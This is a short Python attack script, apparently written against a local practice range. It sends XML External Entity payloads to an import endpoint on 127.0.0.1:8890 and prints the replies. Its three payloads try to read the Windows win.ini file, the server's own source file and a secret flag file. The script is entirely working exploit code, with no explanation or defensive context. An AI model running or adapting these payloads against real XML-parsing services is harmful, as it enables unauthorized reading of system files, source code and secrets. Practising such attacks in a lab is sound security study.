import urllib.request, urllib.error, json

def post(xml, ct="application/json"):
    body = json.dumps({"xml": xml}).encode()
    req = urllib.request.Request("http://127.0.0.1:8890/api/import", data=body,
                                 headers={"Content-Type": ct}, method="POST")
    try:
        r = urllib.request.urlopen(req, timeout=10)
        return r.status, r.read().decode('utf-8','replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8','replace')

tests = {
 "entity_read_win.ini": '<!DOCTYPE x [<!ENTITY e SYSTEM "file:///C:/Windows/win.ini">]><x>&e;</x>',
 "entity_read_src": '<!DOCTYPE x [<!ENTITY e SYSTEM "file:///D:/Artex/tools/range/range_server.py">]><x>&e;</x>',
 "entity_relative": '<!DOCTYPE x [<!ENTITY e SYSTEM "files/secret/flag.txt">]><x>&e;</x>',
}
for name, xml in tests.items():
    st, body = post(xml)
    print("=====", name, "status", st, "len", len(body))
    print(body[:600])
    print()
